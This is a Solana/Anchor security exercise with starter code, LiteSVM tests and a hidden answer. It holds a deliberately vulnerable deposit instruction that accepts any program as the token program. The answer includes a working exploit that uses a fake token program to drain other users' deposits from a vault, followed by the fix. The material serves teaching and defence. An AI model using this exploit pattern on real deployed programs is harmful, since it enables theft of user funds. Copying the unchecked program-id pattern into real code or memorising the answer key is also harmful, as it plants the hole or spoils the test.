# Problem 1313: Arbitrary CPI and the Fake Token Program

- **Difficulty:** Medium
- **Topics:** Anchor, arbitrary CPI, `invoke`, `Program<'info, T>`, program id validation, exploit then fix, LiteSVM
- **Source:** Original. Read [Anchor: account types](https://www.anchor-lang.com/docs/references/account-types)
  and [`Program`](https://docs.rs/anchor-lang/1.2.2/anchor_lang/accounts/program/struct.Program.html).

## Real-world context

**From security reviews:** Neodyme's write-up of common Solana pitfalls lists arbitrary invoke
next to missing owner and signer checks and account confusion
([Neodyme: Solana common pitfalls](https://neodyme.io/en/blog/solana_common_pitfalls)).

Every program that moves tokens by CPI has to know which program it is calling. When the
program id comes from an account that the caller passes, the caller chooses the callee, and a
callee that does nothing makes every transfer look successful. Auditors search for `invoke`
calls whose program id is read from an account and for token program accounts that are not typed
as `Program<'info, Token>`.

## Problem

A small program keeps tokens of one mint in a shared vault and tracks what each user may take
out. The accounts:

- The **vault** is a token account whose authority is the PDA `vault_authority`
  (seeds `[b"vault-authority"]`). Users never hold its key; only the program signs for it.
- `Ledger { owner, credited }` is one PDA per user (seeds `[b"ledger", owner]`).
  `credited` counts the tokens the owner may withdraw. `open_ledger` creates it.

The instructions:

- `deposit_legacy(amount)` (given): moves `amount` tokens from the owner's token account to the
  vault with the helper `send_tokens`, then adds `amount` to `credited`. It is the version
  deployed today, and it has the vulnerability.
- `deposit(amount)`: the successor. Its code is a copy of the legacy one, so it is vulnerable too.
- `withdraw(amount)` (given, correct): subtracts `amount` from `credited` (error
  `LedgerError::InsufficientCredit` when it does not fit) and sends `amount` tokens from the vault to
  the owner's token account, signed by the PDA, through the real SPL Token program.

The tests run real transactions in
[LiteSVM](https://docs.rs/litesvm/0.18.4/litesvm/struct.LiteSVM.html) against your compiled program.

**Part 1, exploit.** Write `exploit(target, view, stolen)`. It returns the instructions of one
transaction that the attacker signs (the test's fee payer pays the fee). The attacker starts
with an empty token account and no deposit, and the transaction must leave `stolen` tokens of
other users in that account. A real attacker would deploy a program of their own that returns
success without moving anything; the test validator has no such program, so the given constant
`FAKE_TOKEN_PROGRAM` plays its part: it is the Compute Budget program, which ignores every
instruction it receives through a CPI. The helpers `deposit_ix` and `withdraw_ix` build the
instructions. Part 1 runs against `Target::Legacy`.

**Part 2, fix.** Fix `deposit` so that the same exploit sent to `Target::Current` fails before any
token or ledger changes, with `LedgerError::WrongTokenProgram` (6000) or Anchor's
`ErrorCode::InvalidProgramId` (3008), while honest deposits through the real SPL Token program
keep working. Leave `deposit_legacy` as it is: it stands for the code that is already deployed.

## Examples

```text
Alice deposits 5_000 tokens and Bob 7_000 tokens (real token program): vault = 12_000.
The attacker holds 0 tokens and has no credit.

exploit(Legacy, stolen = 12_000), sent as one transaction -> ok
    vault = 0, attacker's token account = 12_000
    Alice's and Bob's ledgers still say 5_000 and 7_000: nothing backs them any more

exploit(Current, stolen = 12_000) after the fix        -> error 6000 or 3008
    vault = 12_000, attacker = 0, every ledger unchanged

Carol deposits 1_000 through `deposit` with the real SPL Token program -> ok, credited = 1_000
```

## Constraints

- Part 1: use only `FAKE_TOKEN_PROGRAM` as the fake program, no second signer and no tokens of the
  attacker's own. Do not edit `deposit_legacy`, `send_tokens`, `withdraw` or the tests.
- Part 2: change only the `deposit` instruction and its accounts struct.

## Hints

1. Read `send_tokens`: where does the program id of the instruction it invokes come from?
2. `deposit_legacy` credits the ledger after `send_tokens` returns `Ok`. What does it take for
   `send_tokens` to return `Ok` when the callee is a program that does nothing? Then use `withdraw`
   with the real token program.
3. Typing the account as `Program<'info, Token>` makes Anchor compare its key with the SPL Token
   program id (and check that it is executable) before the handler runs.

## Starter code

Write your code in [`anchor/practice/p1313_arbitrary_cpi_fake_token_program/src/lib.rs`](../anchor/practice/p1313_arbitrary_cpi_fake_token_program/src/lib.rs) (replace every `todo!(...)`, keep the tests unchanged), then build the program and run its tests:

```bash
cd anchor
cargo build-sbf --manifest-path practice/p1313_arbitrary_cpi_fake_token_program/Cargo.toml
cargo test -p p1313_arbitrary_cpi_fake_token_program_practice
```

```rust
use anchor_lang::prelude::*;
use anchor_lang::solana_program::instruction::{AccountMeta, Instruction};
use anchor_lang::solana_program::program::invoke;
use anchor_lang::{InstructionData, ToAccountMetas};
use anchor_spl::token::spl_token::instruction::TokenInstruction;
use anchor_spl::token::{Token, TokenAccount, Transfer};

declare_id!("2qqMmp8bfWVwxZVnHyrHmxqhMkiaGFBthhMtmJEr41Lx");

pub const LEDGER_SEED: &[u8] = b"ledger";
pub const VAULT_AUTHORITY_SEED: &[u8] = b"vault-authority";

/// The attacker's stand-in for "a program that returns success and does nothing": the Compute Budget
/// program, which LiteSVM preloads and which ignores every instruction it gets through a CPI.
pub const FAKE_TOKEN_PROGRAM: Pubkey = pubkey!("ComputeBudget111111111111111111111111111111");

#[program]
pub mod p1313_arbitrary_cpi_fake_token_program {
    use super::*;

    pub fn open_ledger(ctx: Context<OpenLedger>) -> Result<()> {
        ctx.accounts.ledger.set_inner(Ledger {
            owner: ctx.accounts.owner.key(),
            credited: 0,
        });
        Ok(())
    }

    /// The deployed version. Vulnerable: do not edit.
    pub fn deposit_legacy(ctx: Context<DepositLegacy>, amount: u64) -> Result<()> {
        send_tokens(
            &ctx.accounts.token_program.to_account_info(),
            &ctx.accounts.source.to_account_info(),
            &ctx.accounts.vault.to_account_info(),
            &ctx.accounts.owner.to_account_info(),
            amount,
        )?;
        credit(&mut ctx.accounts.ledger, amount)
    }

    /// The successor of `deposit_legacy`: fix it.
    pub fn deposit(ctx: Context<Deposit>, amount: u64) -> Result<()> {
        send_tokens(
            &ctx.accounts.token_program.to_account_info(),
            &ctx.accounts.source.to_account_info(),
            &ctx.accounts.vault.to_account_info(),
            &ctx.accounts.owner.to_account_info(),
            amount,
        )?;
        credit(&mut ctx.accounts.ledger, amount)
    }

    pub fn withdraw(ctx: Context<Withdraw>, amount: u64) -> Result<()> {
        let ledger = &mut ctx.accounts.ledger;
        ledger.credited = ledger
            .credited
            .checked_sub(amount)
            .ok_or(LedgerError::InsufficientCredit)?;
        let signer_seeds: &[&[&[u8]]] = &[&[VAULT_AUTHORITY_SEED, &[ctx.bumps.vault_authority]]];
        anchor_spl::token::transfer(
            CpiContext::new_with_signer(
                ctx.accounts.token_program.key(),
                Transfer {
                    from: ctx.accounts.vault.to_account_info(),
                    to: ctx.accounts.destination.to_account_info(),
                    authority: ctx.accounts.vault_authority.to_account_info(),
                },
                signer_seeds,
            ),
            amount,
        )
    }
}

/// Sends `amount` tokens from `source` to `vault` with a Token `transfer` instruction that is
/// addressed to `token_program` and signed by `owner`. The instruction is assembled by hand: the
/// builder `spl_token::instruction::transfer` would refuse any program id but SPL Token's.
fn send_tokens<'info>(
    token_program: &AccountInfo<'info>,
    source: &AccountInfo<'info>,
    vault: &AccountInfo<'info>,
    owner: &AccountInfo<'info>,
    amount: u64,
) -> Result<()> {
    let ix = Instruction {
        program_id: *token_program.key,
        accounts: vec![
            AccountMeta::new(*source.key, false),
            AccountMeta::new(*vault.key, false),
            AccountMeta::new_readonly(*owner.key, true),
        ],
        data: TokenInstruction::Transfer { amount }.pack(),
    };
    invoke(
        &ix,
        &[
            source.clone(),
            vault.clone(),
            owner.clone(),
            token_program.clone(),
        ],
    )?;
    Ok(())
}

fn credit(ledger: &mut Account<Ledger>, amount: u64) -> Result<()> {
    ledger.credited = ledger
        .credited
        .checked_add(amount)
        .ok_or(LedgerError::Overflow)?;
    Ok(())
}

#[derive(Accounts)]
pub struct OpenLedger<'info> {
    #[account(
        init,
        payer = owner,
        space = 8 + Ledger::INIT_SPACE,
        seeds = [LEDGER_SEED, owner.key().as_ref()],
        bump
    )]
    pub ledger: Account<'info, Ledger>,
    #[account(mut)]
    pub owner: Signer<'info>,
    pub system_program: Program<'info, System>,
}

#[derive(Accounts)]
pub struct DepositLegacy<'info> {
    #[account(mut, seeds = [LEDGER_SEED, owner.key().as_ref()], bump, has_one = owner)]
    pub ledger: Account<'info, Ledger>,
    pub owner: Signer<'info>,
    #[account(mut, token::authority = owner)]
    pub source: Account<'info, TokenAccount>,
    #[account(mut, token::authority = vault_authority)]
    pub vault: Account<'info, TokenAccount>,
    /// CHECK: the PDA that owns the vault; it is only compared with the vault's authority.
    #[account(seeds = [VAULT_AUTHORITY_SEED], bump)]
    pub vault_authority: UncheckedAccount<'info>,
    /// CHECK: the program that executes the transfer. Nothing verifies it.
    pub token_program: UncheckedAccount<'info>,
}

#[derive(Accounts)]
pub struct Deposit<'info> {
    #[account(mut, seeds = [LEDGER_SEED, owner.key().as_ref()], bump, has_one = owner)]
    pub ledger: Account<'info, Ledger>,
    pub owner: Signer<'info>,
    #[account(mut, token::authority = owner)]
    pub source: Account<'info, TokenAccount>,
    #[account(mut, token::authority = vault_authority)]
    pub vault: Account<'info, TokenAccount>,
    /// CHECK: the PDA that owns the vault; it is only compared with the vault's authority.
    #[account(seeds = [VAULT_AUTHORITY_SEED], bump)]
    pub vault_authority: UncheckedAccount<'info>,
    /// CHECK: the program that executes the transfer. Nothing verifies it.
    pub token_program: UncheckedAccount<'info>,
}

#[derive(Accounts)]
pub struct Withdraw<'info> {
    #[account(mut, seeds = [LEDGER_SEED, owner.key().as_ref()], bump, has_one = owner)]
    pub ledger: Account<'info, Ledger>,
    pub owner: Signer<'info>,
    #[account(mut, token::authority = vault_authority)]
    pub vault: Account<'info, TokenAccount>,
    #[account(mut, token::authority = owner)]
    pub destination: Account<'info, TokenAccount>,
    /// CHECK: the PDA that owns the vault; it only signs transfers.
    #[account(seeds = [VAULT_AUTHORITY_SEED], bump)]
    pub vault_authority: UncheckedAccount<'info>,
    pub token_program: Program<'info, Token>,
}

#[account]
#[derive(InitSpace)]
pub struct Ledger {
    pub owner: Pubkey,
    /// Tokens the owner may withdraw.
    pub credited: u64,
}

#[error_code]
pub enum LedgerError {
    #[msg("the token program account is not the SPL Token program")]
    WrongTokenProgram,
    #[msg("the ledger credits fewer tokens than requested")]
    InsufficientCredit,
    #[msg("arithmetic overflow")]
    Overflow,
}

/// Which deposit instruction a transaction goes to.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Target {
    /// `deposit_legacy`, the deployed version.
    Legacy,
    /// `deposit`, the version you fix.
    Current,
}

/// What an attacker can read from the chain before attacking.
#[derive(Clone, Copy, Debug)]
pub struct AttackerView {
    /// The attacker's wallet. It signs the attack transaction.
    pub wallet: Pubkey,
    /// The attacker's empty token account of the vault's mint.
    pub token_account: Pubkey,
    /// The shared vault.
    pub vault: Pubkey,
}

pub fn ledger_address(owner: &Pubkey) -> Pubkey {
    Pubkey::find_program_address(&[LEDGER_SEED, owner.as_ref()], &ID).0
}

pub fn vault_authority_address() -> Pubkey {
    Pubkey::find_program_address(&[VAULT_AUTHORITY_SEED], &ID).0
}

pub fn open_ledger_ix(owner: Pubkey) -> Instruction {
    Instruction {
        program_id: ID,
        accounts: accounts::OpenLedger {
            ledger: ledger_address(&owner),
            owner,
            system_program: anchor_lang::system_program::ID,
        }
        .to_account_metas(None),
        data: instruction::OpenLedger {}.data(),
    }
}

/// A deposit of `amount` tokens from `source` to `vault` that names `token_program` as the program to call.
pub fn deposit_ix(
    target: Target,
    owner: Pubkey,
    source: Pubkey,
    vault: Pubkey,
    token_program: Pubkey,
    amount: u64,
) -> Instruction {
    let ledger = ledger_address(&owner);
    let vault_authority = vault_authority_address();
    match target {
        Target::Legacy => Instruction {
            program_id: ID,
            accounts: accounts::DepositLegacy {
                ledger,
                owner,
                source,
                vault,
                vault_authority,
                token_program,
            }
            .to_account_metas(None),
            data: instruction::DepositLegacy { amount }.data(),
        },
        Target::Current => Instruction {
            program_id: ID,
            accounts: accounts::Deposit {
                ledger,
                owner,
                source,
                vault,
                vault_authority,
                token_program,
            }
            .to_account_metas(None),
            data: instruction::Deposit { amount }.data(),
        },
    }
}

/// A withdrawal of `amount` credited tokens from `vault` to `destination`, through the real SPL Token program.
pub fn withdraw_ix(owner: Pubkey, vault: Pubkey, destination: Pubkey, amount: u64) -> Instruction {
    Instruction {
        program_id: ID,
        accounts: accounts::Withdraw {
            ledger: ledger_address(&owner),
            owner,
            vault,
            destination,
            vault_authority: vault_authority_address(),
            token_program: anchor_spl::token::ID,
        }
        .to_account_metas(None),
        data: instruction::Withdraw { amount }.data(),
    }
}

/// Part 1. The instructions of one transaction, signed by `view.wallet`, that leave `stolen` tokens
/// of other users in `view.token_account`. `view.wallet` has no tokens and no credit.
pub fn exploit(target: Target, view: &AttackerView, stolen: u64) -> Vec<Instruction> {
    todo!("Write your solution here")
}
```

## Tests

<details>
<summary>Show the tests used to check your solution</summary>

```rust
#[cfg(test)]
mod tests {
    use super::*;
    use anchor_lang::AccountDeserialize;
    use test_utils::token::{
        get_spl_account, spl_token::state::Account as SplAccount, CreateAccount, CreateMint, MintTo,
    };
    use test_utils::*;

    struct Fixture {
        svm: LiteSVM,
        payer: Keypair,
        mint: Pubkey,
        vault: Pubkey,
    }

    struct User {
        wallet: Keypair,
        token_account: Pubkey,
    }

    fn fixture() -> Fixture {
        let (mut svm, payer) = test_utils::setup!(ID);
        let mint = CreateMint::new(&mut svm, &payer)
            .decimals(6)
            .send()
            .expect("mint");
        let vault = CreateAccount::new(&mut svm, &payer, &mint)
            .owner(&vault_authority_address())
            .send()
            .expect("vault");
        Fixture {
            svm,
            payer,
            mint,
            vault,
        }
    }

    /// A user with a ledger and a token account holding `tokens`.
    fn new_user(f: &mut Fixture, tokens: u64) -> User {
        let wallet = funded_keypair(&mut f.svm, 10_000_000_000);
        let token_account = CreateAccount::new(&mut f.svm, &f.payer, &f.mint)
            .owner(&wallet.pubkey())
            .send()
            .expect("token account");
        if tokens > 0 {
            MintTo::new(&mut f.svm, &f.payer, &f.mint, &token_account, tokens)
                .send()
                .expect("mint_to");
        }
        send(
            &mut f.svm,
            &f.payer,
            &[open_ledger_ix(wallet.pubkey())],
            &[&wallet],
        )
        .expect("open_ledger");
        User {
            wallet,
            token_account,
        }
    }

    fn deposit(f: &mut Fixture, target: Target, user: &User, amount: u64) -> TransactionResult {
        let ix = deposit_ix(
            target,
            user.wallet.pubkey(),
            user.token_account,
            f.vault,
            anchor_spl::token::ID,
            amount,
        );
        send(&mut f.svm, &f.payer, &[ix], &[&user.wallet])
    }

    fn withdraw(f: &mut Fixture, user: &User, amount: u64) -> TransactionResult {
        let ix = withdraw_ix(user.wallet.pubkey(), f.vault, user.token_account, amount);
        send(&mut f.svm, &f.payer, &[ix], &[&user.wallet])
    }

    fn tokens(f: &Fixture, account: Pubkey) -> u64 {
        get_spl_account::<SplAccount>(&f.svm, &account)
            .expect("token account")
            .amount
    }

    fn credited(f: &Fixture, user: &User) -> u64 {
        let account = f
            .svm
            .get_account(&ledger_address(&user.wallet.pubkey()))
            .expect("ledger exists");
        Ledger::try_deserialize(&mut account.data.as_slice())
            .expect("a Ledger")
            .credited
    }

    fn view_of(f: &Fixture, attacker: &User) -> AttackerView {
        AttackerView {
            wallet: attacker.wallet.pubkey(),
            token_account: attacker.token_account,
            vault: f.vault,
        }
    }

    fn run_exploit(
        f: &mut Fixture,
        target: Target,
        attacker: &User,
        stolen: u64,
    ) -> TransactionResult {
        let ixs = exploit(target, &view_of(f, attacker), stolen);
        send(&mut f.svm, &f.payer, &ixs, &[&attacker.wallet])
    }

    /// Alice (5_000) and Bob (7_000) deposit honestly; returns (alice, bob, attacker).
    fn alice_bob_attacker(f: &mut Fixture, target: Target) -> (User, User, User) {
        let alice = new_user(f, 5_000);
        let bob = new_user(f, 7_000);
        let attacker = new_user(f, 0);
        deposit(f, target, &alice, 5_000).expect("alice deposits");
        deposit(f, target, &bob, 7_000).expect("bob deposits");
        assert_eq!(tokens(f, f.vault), 12_000);
        (alice, bob, attacker)
    }

    fn accepted_rejection(result: &TransactionResult) -> bool {
        let wrong_program = u32::from(LedgerError::WrongTokenProgram);
        let invalid_id = anchor_lang::error::ErrorCode::InvalidProgramId as u32;
        matches!(custom_error(result), Some(code) if code == wrong_program || code == invalid_id)
    }

    #[test]
    fn exploit_drains_the_vault_through_the_legacy_deposit() {
        let mut f = fixture();
        let (alice, bob, attacker) = alice_bob_attacker(&mut f, Target::Legacy);
        assert_eq!(tokens(&f, attacker.token_account), 0);
        run_exploit(&mut f, Target::Legacy, &attacker, 12_000).expect("the exploit succeeds");
        assert_eq!(tokens(&f, f.vault), 0, "the vault is empty");
        assert_eq!(tokens(&f, attacker.token_account), 12_000);
        assert_eq!(credited(&f, &attacker), 0, "the credit was spent");
        assert_eq!(credited(&f, &alice), 5_000);
        assert_eq!(credited(&f, &bob), 7_000);
        let result = withdraw(&mut f, &alice, 5_000);
        assert_eq!(
            custom_error(&result),
            Some(1),
            "SPL Token: insufficient funds, Alice's deposit is gone"
        );
    }

    #[test]
    fn exploit_steals_exactly_the_requested_amount() {
        let mut f = fixture();
        let (alice, bob, attacker) = alice_bob_attacker(&mut f, Target::Legacy);
        run_exploit(&mut f, Target::Legacy, &attacker, 3_000).expect("the exploit succeeds");
        assert_eq!(tokens(&f, f.vault), 9_000);
        assert_eq!(tokens(&f, attacker.token_account), 3_000);
        assert_eq!(credited(&f, &alice) + credited(&f, &bob), 12_000);
    }

    #[test]
    fn current_deposit_rejects_the_fake_token_program() {
        let mut f = fixture();
        let (alice, bob, attacker) = alice_bob_attacker(&mut f, Target::Current);
        let result = run_exploit(&mut f, Target::Current, &attacker, 12_000);
        assert!(
            accepted_rejection(&result),
            "expected WrongTokenProgram (6000) or InvalidProgramId (3008), got {:?}",
            instruction_error(&result)
        );
        assert_eq!(tokens(&f, f.vault), 12_000);
        assert_eq!(tokens(&f, attacker.token_account), 0);
        assert_eq!(credited(&f, &attacker), 0);
        assert_eq!(credited(&f, &alice) + credited(&f, &bob), 12_000);
    }

    #[test]
    fn current_deposit_still_works_with_the_real_token_program() {
        let mut f = fixture();
        let (_alice, _bob, attacker) = alice_bob_attacker(&mut f, Target::Current);
        let result = run_exploit(&mut f, Target::Current, &attacker, 12_000);
        assert!(
            accepted_rejection(&result),
            "the attack must fail first, got {:?}",
            instruction_error(&result)
        );
        let carol = new_user(&mut f, 1_000);
        deposit(&mut f, Target::Current, &carol, 1_000).expect("an honest deposit");
        assert_eq!(credited(&f, &carol), 1_000);
        assert_eq!(tokens(&f, f.vault), 13_000);
        assert_eq!(tokens(&f, carol.token_account), 0);
        withdraw(&mut f, &carol, 400).expect("an honest withdrawal");
        assert_eq!(credited(&f, &carol), 600);
        assert_eq!(tokens(&f, carol.token_account), 400);
        let result = withdraw(&mut f, &carol, 601);
        assert_eq!(
            custom_error(&result),
            Some(u32::from(LedgerError::InsufficientCredit))
        );
    }

    #[test]
    fn current_deposit_accepts_only_the_spl_token_program() {
        let mut f = fixture();
        let (_alice, _bob, attacker) = alice_bob_attacker(&mut f, Target::Current);
        let result = run_exploit(&mut f, Target::Current, &attacker, 1);
        assert!(
            accepted_rejection(&result),
            "the exploit must fail first, got {:?}",
            instruction_error(&result)
        );
        let carol = new_user(&mut f, 100);
        // The Token-2022 and Associated Token programs are real, executable programs, but not the
        // program that owns these token accounts.
        for other in [anchor_spl::token_2022::ID, anchor_spl::associated_token::ID] {
            let ix = deposit_ix(
                Target::Current,
                carol.wallet.pubkey(),
                carol.token_account,
                f.vault,
                other,
                100,
            );
            let result = send(&mut f.svm, &f.payer, &[ix], &[&carol.wallet]);
            assert!(
                accepted_rejection(&result),
                "{other} must be rejected, got {:?}",
                instruction_error(&result)
            );
        }
        assert_eq!(tokens(&f, f.vault), 12_000);
        assert_eq!(tokens(&f, carol.token_account), 100);
    }
}
```

</details>

## Answer

<details>
<summary>Show the answer</summary>

**Idea:** `send_tokens` builds the SPL Token `transfer` instruction with `token_program.key` as
its program id, so the caller decides which program runs. The attacker passes a program that
returns success and moves nothing. The ledger is credited for tokens that never arrived, and
`withdraw`, which does use the real token program, pays them out of other users' deposits. The
exploit is two instructions in one transaction: a deposit of `stolen` through the fake program,
then a withdrawal of `stolen`.

The fix is to make the callee a fixed value. `Program<'info, Token>` compares the account key with
the SPL Token program id and requires the account to be executable; an `address = token::ID`
constraint or a `require_keys_eq!` does the same. The bug needs hand-written code: both
`anchor_spl::token::transfer` and the instruction builder `spl_token::instruction::transfer` refuse a
program id other than SPL Token's (the builder returns `IncorrectProgramId`), so the vulnerable
`send_tokens` assembles the `Instruction` itself and takes its `program_id` from the account.

**Rust concepts:** `Instruction` and `invoke`, `Program<'info, T>` versus `UncheckedAccount`,
PDA signing with `CpiContext::new_with_signer`, building client instructions with
`ToAccountMetas` and `InstructionData`.

```rust
use anchor_lang::prelude::*;
use anchor_lang::solana_program::instruction::{AccountMeta, Instruction};
use anchor_lang::solana_program::program::invoke;
use anchor_lang::{InstructionData, ToAccountMetas};
use anchor_spl::token::spl_token::instruction::TokenInstruction;
use anchor_spl::token::{Token, TokenAccount, Transfer};

declare_id!("2qqMmp8bfWVwxZVnHyrHmxqhMkiaGFBthhMtmJEr41Lx");

pub const LEDGER_SEED: &[u8] = b"ledger";
pub const VAULT_AUTHORITY_SEED: &[u8] = b"vault-authority";

/// The attacker's stand-in for "a program that returns success and does nothing": the Compute Budget
/// program, which LiteSVM preloads and which ignores every instruction it gets through a CPI.
pub const FAKE_TOKEN_PROGRAM: Pubkey = pubkey!("ComputeBudget111111111111111111111111111111");

#[program]
pub mod p1313_arbitrary_cpi_fake_token_program {
    use super::*;

    pub fn open_ledger(ctx: Context<OpenLedger>) -> Result<()> {
        ctx.accounts.ledger.set_inner(Ledger {
            owner: ctx.accounts.owner.key(),
            credited: 0,
        });
        Ok(())
    }

    /// The deployed version. Vulnerable: do not edit.
    pub fn deposit_legacy(ctx: Context<DepositLegacy>, amount: u64) -> Result<()> {
        send_tokens(
            &ctx.accounts.token_program.to_account_info(),
            &ctx.accounts.source.to_account_info(),
            &ctx.accounts.vault.to_account_info(),
            &ctx.accounts.owner.to_account_info(),
            amount,
        )?;
        credit(&mut ctx.accounts.ledger, amount)
    }

    /// The successor of `deposit_legacy`: fix it.
    pub fn deposit(ctx: Context<Deposit>, amount: u64) -> Result<()> {
        send_tokens(
            &ctx.accounts.token_program.to_account_info(),
            &ctx.accounts.source.to_account_info(),
            &ctx.accounts.vault.to_account_info(),
            &ctx.accounts.owner.to_account_info(),
            amount,
        )?;
        credit(&mut ctx.accounts.ledger, amount)
    }

    pub fn withdraw(ctx: Context<Withdraw>, amount: u64) -> Result<()> {
        let ledger = &mut ctx.accounts.ledger;
        ledger.credited = ledger
            .credited
            .checked_sub(amount)
            .ok_or(LedgerError::InsufficientCredit)?;
        let signer_seeds: &[&[&[u8]]] = &[&[VAULT_AUTHORITY_SEED, &[ctx.bumps.vault_authority]]];
        anchor_spl::token::transfer(
            CpiContext::new_with_signer(
                ctx.accounts.token_program.key(),
                Transfer {
                    from: ctx.accounts.vault.to_account_info(),
                    to: ctx.accounts.destination.to_account_info(),
                    authority: ctx.accounts.vault_authority.to_account_info(),
                },
                signer_seeds,
            ),
            amount,
        )
    }
}

/// Sends `amount` tokens from `source` to `vault` with a Token `transfer` instruction that is
/// addressed to `token_program` and signed by `owner`. The instruction is assembled by hand: the
/// builder `spl_token::instruction::transfer` would refuse any program id but SPL Token's.
fn send_tokens<'info>(
    token_program: &AccountInfo<'info>,
    source: &AccountInfo<'info>,
    vault: &AccountInfo<'info>,
    owner: &AccountInfo<'info>,
    amount: u64,
) -> Result<()> {
    let ix = Instruction {
        program_id: *token_program.key,
        accounts: vec![
            AccountMeta::new(*source.key, false),
            AccountMeta::new(*vault.key, false),
            AccountMeta::new_readonly(*owner.key, true),
        ],
        data: TokenInstruction::Transfer { amount }.pack(),
    };
    invoke(
        &ix,
        &[
            source.clone(),
            vault.clone(),
            owner.clone(),
            token_program.clone(),
        ],
    )?;
    Ok(())
}

fn credit(ledger: &mut Account<Ledger>, amount: u64) -> Result<()> {
    ledger.credited = ledger
        .credited
        .checked_add(amount)
        .ok_or(LedgerError::Overflow)?;
    Ok(())
}

#[derive(Accounts)]
pub struct OpenLedger<'info> {
    #[account(
        init,
        payer = owner,
        space = 8 + Ledger::INIT_SPACE,
        seeds = [LEDGER_SEED, owner.key().as_ref()],
        bump
    )]
    pub ledger: Account<'info, Ledger>,
    #[account(mut)]
    pub owner: Signer<'info>,
    pub system_program: Program<'info, System>,
}

#[derive(Accounts)]
pub struct DepositLegacy<'info> {
    #[account(mut, seeds = [LEDGER_SEED, owner.key().as_ref()], bump, has_one = owner)]
    pub ledger: Account<'info, Ledger>,
    pub owner: Signer<'info>,
    #[account(mut, token::authority = owner)]
    pub source: Account<'info, TokenAccount>,
    #[account(mut, token::authority = vault_authority)]
    pub vault: Account<'info, TokenAccount>,
    /// CHECK: the PDA that owns the vault; it is only compared with the vault's authority.
    #[account(seeds = [VAULT_AUTHORITY_SEED], bump)]
    pub vault_authority: UncheckedAccount<'info>,
    /// CHECK: the program that executes the transfer. Nothing verifies it.
    pub token_program: UncheckedAccount<'info>,
}

#[derive(Accounts)]
pub struct Deposit<'info> {
    #[account(mut, seeds = [LEDGER_SEED, owner.key().as_ref()], bump, has_one = owner)]
    pub ledger: Account<'info, Ledger>,
    pub owner: Signer<'info>,
    #[account(mut, token::authority = owner)]
    pub source: Account<'info, TokenAccount>,
    #[account(mut, token::authority = vault_authority)]
    pub vault: Account<'info, TokenAccount>,
    /// CHECK: the PDA that owns the vault; it is only compared with the vault's authority.
    #[account(seeds = [VAULT_AUTHORITY_SEED], bump)]
    pub vault_authority: UncheckedAccount<'info>,
    pub token_program: Program<'info, Token>,
}

#[derive(Accounts)]
pub struct Withdraw<'info> {
    #[account(mut, seeds = [LEDGER_SEED, owner.key().as_ref()], bump, has_one = owner)]
    pub ledger: Account<'info, Ledger>,
    pub owner: Signer<'info>,
    #[account(mut, token::authority = vault_authority)]
    pub vault: Account<'info, TokenAccount>,
    #[account(mut, token::authority = owner)]
    pub destination: Account<'info, TokenAccount>,
    /// CHECK: the PDA that owns the vault; it only signs transfers.
    #[account(seeds = [VAULT_AUTHORITY_SEED], bump)]
    pub vault_authority: UncheckedAccount<'info>,
    pub token_program: Program<'info, Token>,
}

#[account]
#[derive(InitSpace)]
pub struct Ledger {
    pub owner: Pubkey,
    /// Tokens the owner may withdraw.
    pub credited: u64,
}

#[error_code]
pub enum LedgerError {
    #[msg("the token program account is not the SPL Token program")]
    WrongTokenProgram,
    #[msg("the ledger credits fewer tokens than requested")]
    InsufficientCredit,
    #[msg("arithmetic overflow")]
    Overflow,
}

/// Which deposit instruction a transaction goes to.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Target {
    /// `deposit_legacy`, the deployed version.
    Legacy,
    /// `deposit`, the version you fix.
    Current,
}

/// What an attacker can read from the chain before attacking.
#[derive(Clone, Copy, Debug)]
pub struct AttackerView {
    /// The attacker's wallet. It signs the attack transaction.
    pub wallet: Pubkey,
    /// The attacker's empty token account of the vault's mint.
    pub token_account: Pubkey,
    /// The shared vault.
    pub vault: Pubkey,
}

pub fn ledger_address(owner: &Pubkey) -> Pubkey {
    Pubkey::find_program_address(&[LEDGER_SEED, owner.as_ref()], &ID).0
}

pub fn vault_authority_address() -> Pubkey {
    Pubkey::find_program_address(&[VAULT_AUTHORITY_SEED], &ID).0
}

pub fn open_ledger_ix(owner: Pubkey) -> Instruction {
    Instruction {
        program_id: ID,
        accounts: accounts::OpenLedger {
            ledger: ledger_address(&owner),
            owner,
            system_program: anchor_lang::system_program::ID,
        }
        .to_account_metas(None),
        data: instruction::OpenLedger {}.data(),
    }
}

/// A deposit of `amount` tokens from `source` to `vault` that names `token_program` as the program to call.
pub fn deposit_ix(
    target: Target,
    owner: Pubkey,
    source: Pubkey,
    vault: Pubkey,
    token_program: Pubkey,
    amount: u64,
) -> Instruction {
    let ledger = ledger_address(&owner);
    let vault_authority = vault_authority_address();
    match target {
        Target::Legacy => Instruction {
            program_id: ID,
            accounts: accounts::DepositLegacy {
                ledger,
                owner,
                source,
                vault,
                vault_authority,
                token_program,
            }
            .to_account_metas(None),
            data: instruction::DepositLegacy { amount }.data(),
        },
        Target::Current => Instruction {
            program_id: ID,
            accounts: accounts::Deposit {
                ledger,
                owner,
                source,
                vault,
                vault_authority,
                token_program,
            }
            .to_account_metas(None),
            data: instruction::Deposit { amount }.data(),
        },
    }
}

/// A withdrawal of `amount` credited tokens from `vault` to `destination`, through the real SPL Token program.
pub fn withdraw_ix(owner: Pubkey, vault: Pubkey, destination: Pubkey, amount: u64) -> Instruction {
    Instruction {
        program_id: ID,
        accounts: accounts::Withdraw {
            ledger: ledger_address(&owner),
            owner,
            vault,
            destination,
            vault_authority: vault_authority_address(),
            token_program: anchor_spl::token::ID,
        }
        .to_account_metas(None),
        data: instruction::Withdraw { amount }.data(),
    }
}

/// Part 1. The instructions of one transaction, signed by `view.wallet`, that leave `stolen` tokens
/// of other users in `view.token_account`. `view.wallet` has no tokens and no credit.
pub fn exploit(target: Target, view: &AttackerView, stolen: u64) -> Vec<Instruction> {
    vec![
        deposit_ix(
            target,
            view.wallet,
            view.token_account,
            view.vault,
            FAKE_TOKEN_PROGRAM,
            stolen,
        ),
        withdraw_ix(view.wallet, view.vault, view.token_account, stolen),
    ]
}
```

Full tested solution: [`anchor/solutions/p1313_arbitrary_cpi_fake_token_program/src/lib.rs`](../anchor/solutions/p1313_arbitrary_cpi_fake_token_program/src/lib.rs)

</details>
